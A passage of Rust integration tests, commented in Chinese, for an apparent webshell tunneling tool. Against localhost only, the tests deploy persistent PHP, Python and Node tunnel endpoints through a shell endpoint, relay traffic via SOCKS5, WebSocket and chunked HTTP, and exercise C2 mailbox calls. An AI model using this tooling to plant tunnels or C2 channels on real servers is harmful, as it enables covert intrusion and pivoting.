            "https://target.example/app/shell.php?x=1#frag",
            ".dsw_t_abc.php",
        )
        .unwrap();
        assert_eq!(url, "https://target.example/app/.dsw_t_abc.php");
        let root =
            derive_endpoint_url("http://127.0.0.1:8080/shell.php", ".dsw_t_abc.php").unwrap();
        assert_eq!(root, "http://127.0.0.1:8080/.dsw_t_abc.php");
    }

    #[test]
    fn deploy_and_dual_channel_round_trip_against_real_php() {
        if !php_available() {
            eprintln!("跳过：php 不可用");
            return;
        }
        let dir =
            std::env::temp_dir().join(format!("dsw-tunnel-{}", uuid::Uuid::new_v4().simple()));
        let webroot = dir.join("web");
        std::fs::create_dir_all(&webroot).unwrap();
        let server = PhpServer::start(dir.clone());
        let shell_endpoint = format!("http://127.0.0.1:{}/web/shell.php", server.port);
        let settings = AppSettings::default();
        let deployed = deploy_php_carrier(
            &FileOnlyProtocol,
            &DummySession,
            &settings,
            &shell_endpoint,
            webroot.to_str(),
            None,
            None,
        )
        .expect("部署 PHP 隧道载体");
        assert_eq!(deployed.decision.mode, CarrierMode::DualChannel);
        assert!(
            deployed.persistent && deployed.client.is_persistent(),
            "PHP CLI 可用时应拉起常驻端点"
        );
        assert!(
            deployed
                .endpoint_url
                .starts_with(&format!("http://127.0.0.1:{}/web/", server.port))
        );
        assert!(std::path::Path::new(&deployed.remote_path).exists());

        let target = EchoTarget::start(b"ECHO:");
        let reply = deployed
            .client
            .transact(&target.addr(), b"hello via real webshell carrier", 5000)
            .expect("经 PHP 载体完成往返");
        assert_eq!(reply, b"ECHO:hello via real webshell carrier");
        // 文件只以 SHA-256 哈希形式包含令牌校验
        let payload = std::fs::read_to_string(&deployed.remote_path).unwrap();
        assert!(!payload.contains(&deployed.token));

        // 连续第二次转发 + 大载荷（跨多帧 / 触发 WINDOW_UPDATE），验证 stop 标志
        // 清理与窗口背压路径。
        let big_target = EchoTarget::start(b"OK:");
        let big_payload = vec![b'z'; 64 * 1024];
        let big_reply = deployed
            .client
            .transact(&big_target.addr(), &big_payload, 8000)
            .expect("大载荷往返");
        assert_eq!(big_reply.len(), 3 + big_payload.len());
        assert_eq!(&big_reply[..3], b"OK:");
        assert_eq!(&big_reply[3..], &big_payload[..]);

        // 目标不可达：PHP 端点返回 RESET，transact 应明确失败而不是挂死。
        let closed_port = free_port();
        let error = deployed
            .client
            .transact(&format!("127.0.0.1:{closed_port}"), b"x", 3000)
            .expect_err("连接被拒绝应报错");
        assert!(
            error.contains("重置") || error.contains("拒绝") || error.contains("超时"),
            "{error}"
        );
        deployed.client.destroy();
    }

    fn tool_available(name: &str) -> bool {
        std::process::Command::new(name)
            .arg("--version")
            .output()
            .map(|output| output.status.success())
            .unwrap_or(false)
    }

    fn deploy_cgi_runtime_carrier(runtime: TunnelRuntime) -> Option<(CgiServer, DeployedCarrier)> {
        if !tool_available("python3") || (runtime == TunnelRuntime::Node && !tool_available("node"))
        {
            return None;
        }
        let root = std::env::temp_dir().join(format!(
            "dsw-tunnel-{}-{}",
            runtime.label().to_ascii_lowercase(),
            uuid::Uuid::new_v4().simple()
        ));
        let cgi_bin = root.join("cgi-bin");
        std::fs::create_dir_all(&cgi_bin).unwrap();
        let server = CgiServer::start(root);
        let ext = runtime.extension();
        let shell_endpoint = format!("http://127.0.0.1:{}/cgi-bin/shell.{ext}", server.port);
        let settings = AppSettings::default();
        let deployed = deploy_tunnel_carrier(
            &FileOnlyProtocol,
            &DummySession,
            &settings,
            &shell_endpoint,
            Some(cgi_bin.to_str().unwrap()),
            None,
            None,
        )
        .expect("部署 CGI 运行时隧道端点");
        assert_eq!(deployed.runtime, runtime);
        Some((server, deployed))
    }

    #[test]
    fn deploy_python_endpoint_round_trip_through_cgi() {
        let Some((_server, deployed)) = deploy_cgi_runtime_carrier(TunnelRuntime::Python) else {
            eprintln!("跳过：未检测到 python3");
            return;
        };
        assert_eq!(deployed.runtime, TunnelRuntime::Python);
        assert!(deployed.endpoint_url.ends_with(".py"));
        assert!(
            deployed.persistent && deployed.client.is_persistent(),
            "Python CGI 端点在 daemon 可用时应启用常驻模式"
        );
        assert_eq!(deployed.decision.mode, CarrierMode::DualChannel);
        let payload = std::fs::read_to_string(&deployed.remote_path).unwrap();
        assert!(!payload.contains(&deployed.token));
        assert!(payload.contains("hashlib.sha256"));
        let ips = deployed
            .client
            .resolve_host("localhost")
            .expect("目标侧解析");
        assert!(!ips.is_empty(), "Python resolve 应返回 localhost IP");

        let target = EchoTarget::start(b"PY:");
        let reply = deployed
            .client
            .transact(&target.addr(), b"hello python endpoint", 5000)
            .expect("经 Python 端点完成往返");
        assert_eq!(reply, b"PY:hello python endpoint");
        let big_target = EchoTarget::start(b"PYBIG:");
        let big = vec![b'p'; 300 * 1024];
        let big_reply = deployed
            .client
            .transact(&big_target.addr(), &big, 10_000)
            .expect("Python 端点大载荷往返（窗口更新）");
        assert_eq!(big_reply.len(), 6 + big.len());
        assert_eq!(&big_reply[..6], b"PYBIG:");
        assert_eq!(&big_reply[6..], &big[..]);
        deployed.client.destroy();
    }

    #[test]
    fn python_endpoint_persistent_daemon_keeps_socks_stream_across_windows() {
        let Some((_server, deployed)) = deploy_cgi_runtime_carrier(TunnelRuntime::Python) else {
            eprintln!("跳过：未检测到 python3");
            return;
        };
        assert!(deployed.persistent, "Python daemon 应启用常驻模式");
        assert!(deployed.client.is_persistent());
        assert!(
            deployed.client.ensure_persistent(),
            "再次 start 应确认 Python daemon 可用"
        );
        let echo = StreamEcho::start();
        let socks = crate::tunnel::socks5::Socks5TunnelServer::start(
            "tun_py_persist".into(),
            deployed.client.clone(),
            crate::tunnel::socks5::Socks5Options {
                bind: "127.0.0.1:0".into(),
                window_ms: 500,
                allowed_cidrs: vec!["127.0.0.0/8".into()],
                ..Default::default()
            },
        )
        .expect("启动 Python daemon SOCKS5");
        let mut stream = TcpStream::connect(("127.0.0.1", socks.port())).unwrap();
        stream
            .set_read_timeout(Some(Duration::from_secs(10)))
            .unwrap();
        stream
            .set_write_timeout(Some(Duration::from_secs(5)))
            .unwrap();
        crate::proxy_chain::socks5_greet(&mut stream, None).unwrap();
        crate::proxy_chain::socks5_connect(&mut stream, "127.0.0.1", echo.port()).unwrap();
        stream.write_all(b"before-window").unwrap();
        let mut echoed = [0u8; 13];
        stream.read_exact(&mut echoed).unwrap();
        assert_eq!(&echoed, b"before-window");

        // 跨过一个 pull 窗口（500ms）后同一 SOCKS 连接仍可用：
        // 说明 Python daemon 在独立进程中保留了目标 socket 与 outbox 游标。
        thread::sleep(Duration::from_millis(900));
        stream.write_all(b"after-window").unwrap();
        let mut echoed2 = [0u8; 12];
        stream.read_exact(&mut echoed2).unwrap();
        assert_eq!(&echoed2, b"after-window");

        let health = deployed.client.health_check();
        assert!(health.healthy && health.ok, "{health:?}");
        assert!(health.persistent, "{health:?}");
        assert_eq!(health.mode, "dual_channel");

        socks.stop();
        deployed.client.destroy();
        let base = std::env::temp_dir().join(format!(
            "dsw_t_{}",
            &crate::policy::sha256_hex(&deployed.token)[..24]
        ));
        let daemon_file = std::path::PathBuf::from(format!("{}.daemon", base.display()));
        assert!(
            !daemon_file.exists(),
            "destroy 应停止 Python daemon 并清理状态文件"
        );
    }

    #[test]
    fn deploy_node_endpoint_round_trip_through_cgi() {
        let Some((_server, deployed)) = deploy_cgi_runtime_carrier(TunnelRuntime::Node) else {
            eprintln!("跳过：未检测到 python3 或 node");
            return;
        };
        assert_eq!(deployed.runtime, TunnelRuntime::Node);
        assert!(deployed.endpoint_url.ends_with(".js"));
        assert!(
            deployed.persistent && deployed.client.is_persistent(),
            "Node CGI 端点在 daemon 可用时应启用常驻模式"
        );
        assert_eq!(deployed.decision.mode, CarrierMode::DualChannel);
        let payload = std::fs::read_to_string(&deployed.remote_path).unwrap();
        assert!(!payload.contains(&deployed.token));
        assert!(payload.contains("timingSafeEqual"));
        let ips = deployed
            .client
            .resolve_host("localhost")
            .expect("目标侧解析");
        assert!(!ips.is_empty(), "Node resolve 应返回 localhost IP");

        let target = EchoTarget::start(b"JS:");
        let reply = deployed
            .client
            .transact(&target.addr(), b"hello node endpoint", 5000)
            .expect("经 Node 端点完成往返");
        assert_eq!(reply, b"JS:hello node endpoint");
        deployed.client.destroy();
    }

    #[test]
    fn node_endpoint_persistent_daemon_keeps_socks_stream_across_windows() {
        let Some((_server, deployed)) = deploy_cgi_runtime_carrier(TunnelRuntime::Node) else {
            eprintln!("跳过：未检测到 python3 或 node");
            return;
        };
        assert!(deployed.persistent, "Node daemon 应启用常驻模式");
        assert!(deployed.client.is_persistent());
        assert!(
            deployed.client.ensure_persistent(),
            "再次 start 应确认 Node daemon 可用"
        );
        let echo = StreamEcho::start();
        let socks = crate::tunnel::socks5::Socks5TunnelServer::start(
            "tun_node_persist".into(),
            deployed.client.clone(),
            crate::tunnel::socks5::Socks5Options {
                bind: "127.0.0.1:0".into(),
                window_ms: 500,
                allowed_cidrs: vec!["127.0.0.0/8".into()],
                ..Default::default()
            },
        )
        .expect("启动 Node daemon SOCKS5");
        let mut stream = TcpStream::connect(("127.0.0.1", socks.port())).unwrap();
        stream
            .set_read_timeout(Some(Duration::from_secs(10)))
            .unwrap();
        stream
            .set_write_timeout(Some(Duration::from_secs(5)))
            .unwrap();
        crate::proxy_chain::socks5_greet(&mut stream, None).unwrap();
        crate::proxy_chain::socks5_connect(&mut stream, "127.0.0.1", echo.port()).unwrap();
        stream.write_all(b"before-window").unwrap();
        let mut echoed = [0u8; 13];
        stream.read_exact(&mut echoed).unwrap();
        assert_eq!(&echoed, b"before-window");

        // 跨过一个 pull 窗口（500ms）后同一 SOCKS 连接仍可用：
        // 说明 Node daemon 在独立进程中保留了目标 socket 与 outbox 游标。
        thread::sleep(Duration::from_millis(900));
        stream.write_all(b"after-window").unwrap();
        let mut echoed2 = [0u8; 12];
        stream.read_exact(&mut echoed2).unwrap();
        assert_eq!(&echoed2, b"after-window");

        let health = deployed.client.health_check();
        assert!(health.healthy && health.ok, "{health:?}");
        assert!(health.persistent, "{health:?}");
        assert_eq!(health.mode, "dual_channel");

        socks.stop();
        deployed.client.destroy();
        let base = std::env::temp_dir().join(format!(
            "dsw_t_{}",
            &crate::policy::sha256_hex(&deployed.token)[..24]
        ));
        let daemon_file = std::path::PathBuf::from(format!("{}.daemon", base.display()));
        assert!(
            !daemon_file.exists(),
            "destroy 应停止 Node daemon 并清理状态文件"
        );
    }

    #[test]
    fn python_standalone_websocket_full_duplex_round_trip() {
        if !tool_available("python3") {
            eprintln!("跳过：未检测到 python3");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-py-ws-{}",
            uuid::Uuid::new_v4().simple()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let token = "python-ws-test-token";
        let token_hash = crate::policy::sha256_hex(token);
        let payload = crate::tunnel::endpoints::build_payload(TunnelRuntime::Python, &token_hash)
            .expect("构建 Python 端点载荷");
        let script = dir.join("tunnel.py");
        std::fs::write(&script, payload).unwrap();
        let port = free_port();
        let mut child = std::process::Command::new("python3")
            .arg(&script)
            .arg("serve")
            .arg(port.to_string())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("启动 Python 独立隧道服务");
        assert!(
            crate::protocol::wait_http_ready(port, 10_000),
            "Python 独立隧道服务未就绪"
        );
        let settings = AppSettings::default();
        let client = PhpCarrierClient::new(
            format!("http://127.0.0.1:{port}/shell.py"),
            token,
            &settings,
        );
        let probe = client.probe().expect("探测 Python WebSocket 载体");
        assert!(
            probe.upgrade_supported,
            "Python 独立服务应声明并接受 WebSocket Upgrade"
        );
        let decision = crate::tunnel::carrier::select_carrier(&probe);
        assert_eq!(decision.mode, CarrierMode::FullDuplex);
        client
            .enable_full_duplex()
            .expect("建立 Python WebSocket 全双工会话");
        assert!(client.is_full_duplex());
        let health = client.health_check();
        assert!(
            health.healthy && health.ok,
            "Python WS 健康检查应通过：{health:?}"
        );
        assert_eq!(health.mode, "full_duplex");

        let target = EchoTarget::start(b"PYWS:");
        let reply = client
            .transact(&target.addr(), b"hello python ws", 5000)
            .expect("经 Python WebSocket 完成小载荷往返");
        assert_eq!(reply, b"PYWS:hello python ws");

        let big_prefix = b"PYWSBIG:";
        let big_target = EchoTarget::start(big_prefix);
        let big = vec![b'p'; 64 * 1024];
        let big_reply = client
            .transact(&big_target.addr(), &big, 10_000)
            .expect("经 Python WebSocket 完成大载荷往返");
        assert_eq!(big_reply.len(), big_prefix.len() + big.len());
        assert_eq!(&big_reply[..big_prefix.len()], big_prefix);
        assert_eq!(&big_reply[big_prefix.len()..], &big[..]);

        let id = client
            .c2_mailbox_put(b"py-standalone-cgi")
            .expect("Python 独立服务 CGI 代理应支持邮箱投递");
        assert_eq!(id, 1);
        let batch = client
            .c2_mailbox_get(0, 10)
            .expect("Python 独立服务 CGI 代理应支持邮箱拉取");
        assert_eq!(batch.messages.len(), 1);
        assert_eq!(batch.messages[0].data, b"py-standalone-cgi");

        client.destroy();
        let _ = child.kill();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn python_standalone_http_chunked_duplex_round_trip() {
        if !tool_available("python3") {
            eprintln!("跳过：未检测到 python3");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-py-httpduplex-{}",
            uuid::Uuid::new_v4().simple()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let token = "python-http-duplex-test-token";
        let token_hash = crate::policy::sha256_hex(token);
        let payload = crate::tunnel::endpoints::build_payload(TunnelRuntime::Python, &token_hash)
            .expect("构建 Python 端点载荷");
        let script = dir.join("tunnel.py");
        std::fs::write(&script, payload).unwrap();
        let port = free_port();
        let mut child = std::process::Command::new("python3")
            .arg(&script)
            .arg("serve")
            .arg(port.to_string())
            .env("DSW_DISABLE_WS", "1")
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("启动 Python 独立隧道服务（禁用 WS）");
        assert!(
            crate::protocol::wait_http_ready(port, 10_000),
            "Python 独立隧道服务未就绪"
        );
        let settings = AppSettings::default();
        let client = PhpCarrierClient::new(
            format!("http://127.0.0.1:{port}/shell.py"),
            token,
            &settings,
        );
        let probe = client.probe().expect("探测 Python HTTP 分块双向流载体");
        assert!(!probe.upgrade_supported);
        assert!(probe.request_streaming);
        assert!(probe.chunked_response_flush);
        let decision = crate::tunnel::carrier::select_carrier(&probe);
        assert_eq!(decision.mode, CarrierMode::HalfDuplexChunked);
        client
            .enable_half_duplex_chunked()
            .expect("建立 Python HTTP 分块双向流会话");
        assert!(client.is_half_duplex_chunked());
        let health = client.health_check();
        assert!(
            health.healthy && health.ok,
            "Python HTTP 分块流健康检查应通过：{health:?}"
        );
        assert_eq!(health.mode, "half_duplex_chunked");

        let target = EchoTarget::start(b"PYHCHUNK:");
        let reply = client
            .transact(&target.addr(), b"python http duplex", 5000)
            .expect("经 Python HalfDuplexChunked 完成小载荷往返");
        assert_eq!(reply, b"PYHCHUNK:python http duplex");

        let big_prefix = b"PYHCHUNKBIG:";
        let big_target = EchoTarget::start(big_prefix);
        let big = vec![b'q'; 64 * 1024];
        let big_reply = client
            .transact(&big_target.addr(), &big, 10_000)
            .expect("经 Python HalfDuplexChunked 完成大载荷往返");
        assert_eq!(big_reply.len(), big_prefix.len() + big.len());
        assert_eq!(&big_reply[..big_prefix.len()], big_prefix);
        assert_eq!(&big_reply[big_prefix.len()..], &big[..]);

        let id = client
            .c2_mailbox_put(b"py-http-duplex-cgi")
            .expect("Python HTTP 分块流下 CGI 邮箱投递");
        assert_eq!(id, 1);
        let batch = client.c2_mailbox_get(0, 10).expect("CGI 邮箱拉取");
        assert_eq!(batch.messages.len(), 1);
        assert_eq!(batch.messages[0].data, b"py-http-duplex-cgi");

        client.destroy();
        let _ = child.kill();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn node_standalone_websocket_full_duplex_round_trip() {
        if !tool_available("node") {
            eprintln!("跳过：未检测到 node");
            return;
        }
        let dir =
            std::env::temp_dir().join(format!("dsw-tunnel-ws-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&dir).unwrap();
        let token = "ws-full-duplex-test-token";
        let token_hash = crate::policy::sha256_hex(token);
        let payload = crate::tunnel::endpoints::build_payload(TunnelRuntime::Node, &token_hash)
            .expect("构建 Node 端点载荷");
        let script = dir.join("tunnel.js");
        std::fs::write(&script, payload).unwrap();
        let port = free_port();
        let mut child = std::process::Command::new("node")
            .arg(&script)
            .arg(port.to_string())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("启动 Node 独立隧道服务");
        assert!(
            crate::protocol::wait_http_ready(port, 10_000),
            "Node 独立隧道服务未就绪"
        );
        let settings = AppSettings::default();
        let client = PhpCarrierClient::new(
            format!("http://127.0.0.1:{port}/shell.js"),
            token,
            &settings,
        );
        let probe = client.probe().expect("探测 Node WebSocket 载体");
        assert!(
            probe.upgrade_supported,
            "独立 Node 端点应声明并接受 WebSocket Upgrade"
        );
        let decision = crate::tunnel::carrier::select_carrier(&probe);
        assert_eq!(decision.mode, CarrierMode::FullDuplex);
        client
            .enable_full_duplex()
            .expect("建立 WebSocket 全双工会话");
        assert!(client.is_full_duplex());
        let health = client.health_check();
        assert!(health.healthy && health.ok, "WS 健康检查应通过：{health:?}");
        assert_eq!(health.mode, "full_duplex");
        assert!(health.full_duplex);
        assert_eq!(health.ws_closed, Some(false));

        let target = EchoTarget::start(b"WS:");
        let reply = client
            .transact(&target.addr(), b"hello ws full duplex", 5000)
            .expect("经 WebSocket FullDuplex 完成小载荷往返");
        assert_eq!(reply, b"WS:hello ws full duplex");

        let big_target = EchoTarget::start(b"WSBIG:");
        let big = vec![b'w'; 200 * 1024];
        let big_reply = client
            .transact(&big_target.addr(), &big, 10_000)
            .expect("经 WebSocket FullDuplex 完成大载荷往返");
        assert_eq!(big_reply.len(), 6 + big.len());
        assert_eq!(&big_reply[..6], b"WSBIG:");
        assert_eq!(&big_reply[6..], &big[..]);

        client.destroy();
        let _ = child.kill();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn node_standalone_websocket_full_duplex_through_connect_proxy() {
        if !tool_available("node") || !tool_available("python3") {
            eprintln!("跳过：需要 node 与 python3");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-ws-proxy-{}",
            uuid::Uuid::new_v4().simple()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let token = "ws-proxy-test-token";
        let token_hash = crate::policy::sha256_hex(token);
        let payload = crate::tunnel::endpoints::build_payload(TunnelRuntime::Node, &token_hash)
            .expect("构建 Node 端点载荷");
        let script = dir.join("tunnel.js");
        std::fs::write(&script, payload).unwrap();
        let port = free_port();
        let mut child = std::process::Command::new("node")
            .arg(&script)
            .arg(port.to_string())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("启动 Node 独立隧道服务");
        assert!(
            crate::protocol::wait_http_ready(port, 10_000),
            "Node 独立隧道服务未就绪"
        );
        let proxy = ConnectProxy::start(Some(("dsw", "secret")));
        let endpoint = format!("http://127.0.0.1:{port}/shell.js");

        let wrong_settings = AppSettings {
            proxy: Some(format!("http://dsw:wrong@127.0.0.1:{}", proxy.port)),
            ..AppSettings::default()
        };
        let wrong_client = PhpCarrierClient::new(endpoint.clone(), token, &wrong_settings);
        assert!(wrong_client.probe().is_err(), "代理鉴权失败时探测必须失败");

        let settings = AppSettings {
            proxy: Some(format!("http://dsw:secret@127.0.0.1:{}", proxy.port)),
            ..AppSettings::default()
        };
        let client = PhpCarrierClient::new(endpoint, token, &settings);
        let probe = client.probe().expect("经 CONNECT 代理探测 WebSocket 载体");
        assert!(
            probe.upgrade_supported,
            "经 CONNECT 代理应能完成 WebSocket Upgrade"
        );
        let decision = crate::tunnel::carrier::select_carrier(&probe);
        assert_eq!(decision.mode, CarrierMode::FullDuplex);
        client
            .enable_full_duplex()
            .expect("经 CONNECT 代理建立 WebSocket 全双工会话");
        assert!(client.is_full_duplex());
        let health = client.health_check();
        assert!(
            health.healthy && health.ok,
            "代理 WS 健康检查应通过：{health:?}"
        );
        assert_eq!(health.mode, "full_duplex");

        let target = EchoTarget::start(b"WSPROXY:");
        let reply = client
            .transact(&target.addr(), b"websocket via connect proxy", 5000)
            .expect("经 CONNECT 代理完成 WebSocket Echo 往返");
        assert_eq!(reply, b"WSPROXY:websocket via connect proxy");

        client.destroy();
        drop(proxy);
        let _ = child.kill();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn node_standalone_http_chunked_duplex_through_connect_proxy() {
        if !tool_available("node") || !tool_available("python3") {
            eprintln!("跳过：需要 node 与 python3");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-httpduplex-proxy-{}",
            uuid::Uuid::new_v4().simple()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let token = "http-duplex-proxy-token";
        let token_hash = crate::policy::sha256_hex(token);
        let payload = crate::tunnel::endpoints::build_payload(TunnelRuntime::Node, &token_hash)
            .expect("构建 Node 端点载荷");
        let script = dir.join("tunnel.js");
        std::fs::write(&script, payload).unwrap();
        let port = free_port();
        let mut child = std::process::Command::new("node")
            .arg(&script)
            .arg(port.to_string())
            .env("DSW_DISABLE_WS", "1")
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("启动 Node 独立隧道服务（禁用 WS）");
        assert!(
            crate::protocol::wait_http_ready(port, 10_000),
            "Node 独立隧道服务未就绪"
        );
        let proxy = ConnectProxy::start(None);
        let settings = AppSettings {
            proxy: Some(format!("http://127.0.0.1:{}", proxy.port)),
            ..AppSettings::default()
        };
        let client = PhpCarrierClient::new(
            format!("http://127.0.0.1:{port}/shell.js"),
            token,
            &settings,
        );
        let probe = client
            .probe()
            .expect("经 CONNECT 代理探测 HTTP 分块双向流载体");
        assert!(!probe.upgrade_supported);
        assert!(probe.request_streaming);
        assert!(probe.chunked_response_flush);
        let decision = crate::tunnel::carrier::select_carrier(&probe);
        assert_eq!(decision.mode, CarrierMode::HalfDuplexChunked);
        client
            .enable_half_duplex_chunked()
            .expect("经 CONNECT 代理建立 HTTP 分块双向流会话");
        assert!(client.is_half_duplex_chunked());
        let health = client.health_check();
        assert!(
            health.healthy && health.ok,
            "代理 HTTP 分块流健康检查应通过：{health:?}"
        );
        assert_eq!(health.mode, "half_duplex_chunked");

        let target = EchoTarget::start(b"HDPROXY:");
        let reply = client
            .transact(&target.addr(), b"http duplex via connect proxy", 5000)
            .expect("经 CONNECT 代理完成 HTTP 分块流 Echo 往返");
        assert_eq!(reply, b"HDPROXY:http duplex via connect proxy");

        client.destroy();
        drop(proxy);
        let _ = child.kill();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn node_standalone_websocket_full_duplex_through_socks5_proxy() {
        if !tool_available("node") || !tool_available("python3") {
            eprintln!("跳过：需要 node 与 python3");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-ws-socks5-{}",
            uuid::Uuid::new_v4().simple()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let token = "ws-socks5-proxy-token";
        let token_hash = crate::policy::sha256_hex(token);
        let payload = crate::tunnel::endpoints::build_payload(TunnelRuntime::Node, &token_hash)
            .expect("构建 Node 端点载荷");
        let script = dir.join("tunnel.js");
        std::fs::write(&script, payload).unwrap();
        let port = free_port();
        let mut child = std::process::Command::new("node")
            .arg(&script)
            .arg(port.to_string())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("启动 Node 独立隧道服务");
        assert!(
            crate::protocol::wait_http_ready(port, 10_000),
            "Node 独立隧道服务未就绪"
        );
        let proxy = Socks5Proxy::start(Some(("dsw", "secret")));
        let endpoint = format!("http://127.0.0.1:{port}/shell.js");

        let wrong_settings = AppSettings {
            proxy: Some(format!("socks5://dsw:wrong@127.0.0.1:{}", proxy.port)),
            ..AppSettings::default()
        };
        let wrong_client = PhpCarrierClient::new(endpoint.clone(), token, &wrong_settings);
        assert!(
            wrong_client.probe().is_err(),
            "SOCKS5 认证失败时探测必须失败"
        );

        let settings = AppSettings {
            proxy: Some(format!("socks5://dsw:secret@127.0.0.1:{}", proxy.port)),
            ..AppSettings::default()
        };
        let client = PhpCarrierClient::new(endpoint, token, &settings);
        let probe = client.probe().expect("经 SOCKS5 代理探测 WebSocket 载体");
        assert!(
            probe.upgrade_supported,
            "经 SOCKS5 代理应能完成 WebSocket Upgrade"
        );
        let decision = crate::tunnel::carrier::select_carrier(&probe);
        assert_eq!(decision.mode, CarrierMode::FullDuplex);
        client
            .enable_full_duplex()
            .expect("经 SOCKS5 代理建立 WebSocket 全双工会话");
        assert!(client.is_full_duplex());
        let health = client.health_check();
        assert!(
            health.healthy && health.ok,
            "SOCKS5 代理 WS 健康检查应通过：{health:?}"
        );
        assert_eq!(health.mode, "full_duplex");

        let target = EchoTarget::start(b"WSSOCKS:");
        let reply = client
            .transact(&target.addr(), b"websocket via socks5 proxy", 5000)
            .expect("经 SOCKS5 代理完成 WebSocket Echo 往返");
        assert_eq!(reply, b"WSSOCKS:websocket via socks5 proxy");

        client.destroy();
        drop(proxy);
        let _ = child.kill();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn node_standalone_http_chunked_duplex_through_socks5_proxy() {
        if !tool_available("node") || !tool_available("python3") {
            eprintln!("跳过：需要 node 与 python3");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-httpduplex-socks5-{}",
            uuid::Uuid::new_v4().simple()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let token = "http-duplex-socks5-token";
        let token_hash = crate::policy::sha256_hex(token);
        let payload = crate::tunnel::endpoints::build_payload(TunnelRuntime::Node, &token_hash)
            .expect("构建 Node 端点载荷");
        let script = dir.join("tunnel.js");
        std::fs::write(&script, payload).unwrap();
        let port = free_port();
        let mut child = std::process::Command::new("node")
            .arg(&script)
            .arg(port.to_string())
            .env("DSW_DISABLE_WS", "1")
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("启动 Node 独立隧道服务（禁用 WS）");
        assert!(
            crate::protocol::wait_http_ready(port, 10_000),
            "Node 独立隧道服务未就绪"
        );
        let proxy = Socks5Proxy::start(None);
        let settings = AppSettings {
            proxy: Some(format!("socks5h://127.0.0.1:{}", proxy.port)),
            ..AppSettings::default()
        };
        let client = PhpCarrierClient::new(
            format!("http://127.0.0.1:{port}/shell.js"),
            token,
            &settings,
        );
        let probe = client
            .probe()
            .expect("经 SOCKS5 代理探测 HTTP 分块双向流载体");
        assert!(!probe.upgrade_supported);
        assert!(probe.request_streaming);
        assert!(probe.chunked_response_flush);
        let decision = crate::tunnel::carrier::select_carrier(&probe);
        assert_eq!(decision.mode, CarrierMode::HalfDuplexChunked);
        client
            .enable_half_duplex_chunked()
            .expect("经 SOCKS5 代理建立 HTTP 分块双向流会话");
        assert!(client.is_half_duplex_chunked());
        let health = client.health_check();
        assert!(
            health.healthy && health.ok,
            "SOCKS5 代理 HTTP 分块流健康检查应通过：{health:?}"
        );
        assert_eq!(health.mode, "half_duplex_chunked");

        let target = EchoTarget::start(b"HDSOCKS:");
        let reply = client
            .transact(&target.addr(), b"http duplex via socks5 proxy", 5000)
            .expect("经 SOCKS5 代理完成 HTTP 分块流 Echo 往返");
        assert_eq!(reply, b"HDSOCKS:http duplex via socks5 proxy");

        client.destroy();
        drop(proxy);
        let _ = child.kill();
        let _ = child.wait();
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn node_standalone_http_chunked_duplex_round_trip() {
        if !tool_available("node") {
            eprintln!("跳过：未检测到 node");
            return;
        }
        let dir = std::env::temp_dir().join(format!(
            "dsw-tunnel-httpduplex-{}",
            uuid::Uuid::new_v4().simple()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let token = "http-duplex-test-token";
        let token_hash = crate::policy::sha256_hex(token);
        let payload = crate::tunnel::endpoints::build_payload(TunnelRuntime::Node, &token_hash)
            .expect("构建 Node 端点载荷");
        let script = dir.join("tunnel.js");
        std::fs::write(&script, payload).unwrap();
        let port = free_port();
        let mut child = std::process::Command::new("node")
            .arg(&script)
            .arg(port.to_string())
            .env("DSW_DISABLE_WS", "1")
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null())
            .spawn()
            .expect("启动 Node 独立隧道服务（禁用 WS）");
        assert!(
            crate::protocol::wait_http_ready(port, 10_000),
            "Node 独立隧道服务未就绪"
        );
        let settings = AppSettings::default();
        let client = PhpCarrierClient::new(
            format!("http://127.0.0.1:{port}/shell.js"),
            token,
            &settings,
        );
        let probe = client.probe().expect("探测 HTTP 分块双向流载体");
        assert!(
            !probe.upgrade_supported,
            "DSW_DISABLE_WS=1 时不应声明或接受 WebSocket Upgrade"
        );
        assert!(
            probe.request_streaming,
            "Node 独立服务应支持分块请求体流式发送"
        );
        assert!(
            probe.chunked_response_flush,
            "Node 独立服务的分块响应应可实时 flush"
        );
        assert!(!probe.buffering_detected);
        let decision = crate::tunnel::carrier::select_carrier(&probe);
        assert_eq!(
            decision.mode,
            CarrierMode::HalfDuplexChunked,
            "WS 不可用但 HTTP 分块双向流可用时应选择 HalfDuplexChunked"
        );
        client
            .enable_half_duplex_chunked()
            .expect("建立 HTTP 分块双向流会话");
        assert!(client.is_half_duplex_chunked());
        let health = client.health_check();
        assert!(
            health.healthy && health.ok,
            "HTTP 分块流健康检查应通过：{health:?}"
        );
